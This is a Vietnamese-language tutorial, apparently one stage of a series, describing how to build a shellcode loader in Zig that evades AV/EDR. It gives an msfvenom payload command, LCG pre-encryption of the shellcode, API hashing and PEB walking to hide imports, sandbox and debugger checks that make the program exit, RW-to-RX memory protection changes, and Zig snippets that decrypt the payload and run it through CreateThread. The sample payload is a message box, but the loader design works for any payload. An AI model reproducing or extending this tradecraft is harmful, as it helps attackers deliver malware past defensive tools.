# Stage 1: Advanced Shellcode Loader Implementation

**Kiến thức cần biết:**
- Kiến trúc của 1 file PE (DOS Header, NT Headers, Export Directory).
- Các cấu trúc dữ liệu tiến trình: PEB (Process Environment Block), Ldr (Loader Data).
- Thuật toán XOR, Rolling Key (LCG).
- Windows API và cách chúng hoạt động trong bộ nhớ.
- Zig 0.16.0 syntax và WINAPI calling convention.

---

## I. Mục tiêu của Stage
Mục đích của loader là tiêm shellcode (PIC - Positional Independent Code) vào bộ nhớ của tiến trình và thực thi nó mà không để lại dấu vết cho AV/EDR. 

Kỹ thuật trọng tâm: **Pre-encryption** (Mã hóa trước khi biên dịch) để triệt tiêu mọi string signatures trong file EXE.

## II. Mạch suy nghĩ
- **Vấn đề 1**: Vùng nhớ `RWX` là một "red flag" cực lớn cho EDR.
    - **Giải pháp**: Quy trình **RW -> RX**. Cấp phát `PAGE_READWRITE`, nạp shellcode, sau đó dùng `VirtualProtect` chuyển sang `PAGE_EXECUTE_READ` trước khi chạy.
- **Vấn đề 2**: Lưu trữ shellcode plaintext hoặc dùng `comptime` đơn giản vẫn có thể để lại dấu vết trong data section.
    - **Giải pháp**: **Pre-encryption**. Mã hóa shellcode bằng script Python bên ngoài (`LCG algorithm`) thành file `.enc`, sau đó mới nhúng vào Zig.
- **Vấn đề 3**: Sử dụng API trực tiếp để lại dấu vết trong IAT.
    - **Giải pháp**: **API Hashing & PEB Walking**. Tìm địa chỉ hàm trực tiếp từ bộ nhớ DLL để bypass IAT detection.

## III. Anti-debug và Anti-analysis
Loader thực hiện kiểm tra môi trường nghiêm ngặt. Nếu phát hiện bất kỳ dấu hiệu nào của máy ảo (VM) hoặc Sandbox, chương trình sẽ tự thoát:
1. **BeingDebugged**: Kiểm tra cờ trong PEB.
2. **Resource Check**: CPU < 4 nhân, RAM < 4GB, Disk < 60GB.
3. **Uptime Check**: Máy mới khởi động < 30 phút (đặc trưng của Sandbox quét file).

---

## IV. Quy trình chuẩn bị Payload (Pre-encryption)

Để đảm bảo tuyệt đối không có plaintext shellcode (như chuỗi "good_boy") xuất hiện trong file EXE, ta phải mã hóa shellcode **trước khi** đưa vào trình biên dịch Zig.

1.  **Tạo Shellcode thô**: `msfvenom -p windows/x64/messagebox TEXT="good_boy" TITLE="oke" -f raw -o loader.bin`
2.  **Mã hóa Shellcode**: Dùng script Python (`encrypt.py`) sử dụng thuật toán LCG để chuyển `loader.bin` -> `loader.enc`.
3.  **Nhúng vào Zig**: Dùng `@embedFile("loader.enc")` để đảm bảo compiler chỉ thấy dữ liệu đã xáo trộn.

---

## V. Kỹ thuật Triển khai (Technical Implementation)

### 1. Windows API Interop & Type Aliases
Zig 0.16.0 yêu cầu định nghĩa rõ ràng Calling Convention và kiểu dữ liệu tương đương với Windows. Theo quy chuẩn dự án, các type alias phải dùng `UPPER_CASE`.
```zig
const WINAPI = std.builtin.CallingConvention.winapi;
const VIRTUAL_ALLOC_FN = *const fn (?windows.LPVOID, usize, windows.DWORD, windows.DWORD) callconv(WINAPI) ?windows.LPVOID;
const CREATE_THREAD_FN = *const fn (?*anyopaque, usize, *anyopaque, ?*anyopaque, u32, ?*u32) callconv(WINAPI) ?windows.HANDLE;
```

### 2. API Hashing & PEB Traversal
Kỹ thuật để tìm địa chỉ hàm mà không dùng `GetProcAddress`, tránh bảng IAT.
1.  **Lấy PEB**: Dùng inline assembly `mov %%gs:0x60`.
2.  **Duyệt Module**: Duyệt `Ldr->InLoadOrderModuleList` để tìm base address của DLL.
3.  **Duyệt Export Table**: So sánh Hash tên hàm (additiveHash) để lấy địa chỉ thực.

### 3. Cấp phát & Căn chỉnh bộ nhớ (Memory Alignment)
Shellcode phải được căn chỉnh theo kích thước trang (0x1000) để `VirtualAlloc` hoạt động tối ưu.
```zig
const page_size: usize = 0x1000;
const alloc_size = (sc_len + page_size - 1) & ~(page_size - 1);
```

### 4. Decoy Logic & Silent Main Pattern (New Standard)
Trong Zig 0.16.0, ta chuyển từ pattern **Juicy Main** sang **Silent Main** để loại bỏ các chuỗi (strings) rác từ `std.process.Init` và `ntdll.dll`:

- **Silent Main**: Sử dụng entry point không tham số `pub fn main() void`.
- **Manual Resource Management**: Tự khởi tạo `ArenaAllocator` và parse command line qua raw Windows API (`GetCommandLineW`, `CommandLineToArgvW`).
- **Junk Code**: Thực hiện các thao tác file I/O bằng WinAPI thuần (`CreateFileW`, `WriteFile`) thay vì `std.Io`.

```zig
pub fn main() void {
    var arena_impl = std.heap.ArenaAllocator.init(std.heap.page_allocator);
    defer arena_impl.deinit();
    const arena = arena_impl.allocator();
    
    // Parse arguments thủ công để tránh IAT/String leaks
    const cmd_line = GetCommandLineW();
    // ... logic decoy
}
```

### 5. Giải mã Rolling Key (LCG) & Thực thi Thread
Giải mã shellcode trực tiếp từ phân đoạn `.rdata` vào vùng nhớ đích và thực thi qua Thread để duy trì quyền kiểm soát.

```zig
// 1. Giải mã Rolling Key (LCG)
var decrypt_state = LCG_SEED;
for (ENCRYPTED_SHELLCODE, 0..) |b, i| {
    decrypt_state = decrypt_state *% 1103515245 +% 12345;
    dest[i] = b ^ @as(u8, @truncate(decrypt_state));
}

// 2. Thực thi qua CreateThread
const thread_handle = ct(null, 0, addr, null, 0, null);
if (thread_handle) |h| {
    _ = wt(h, 0xFFFFFFFF); // Đợi shellcode hoàn thành
    _ = cl(h);             // Đóng handle
}
```

---
*Ghi chú: Luôn biên dịch với cờ **-O ReleaseSmall** và **-fstrip**.*
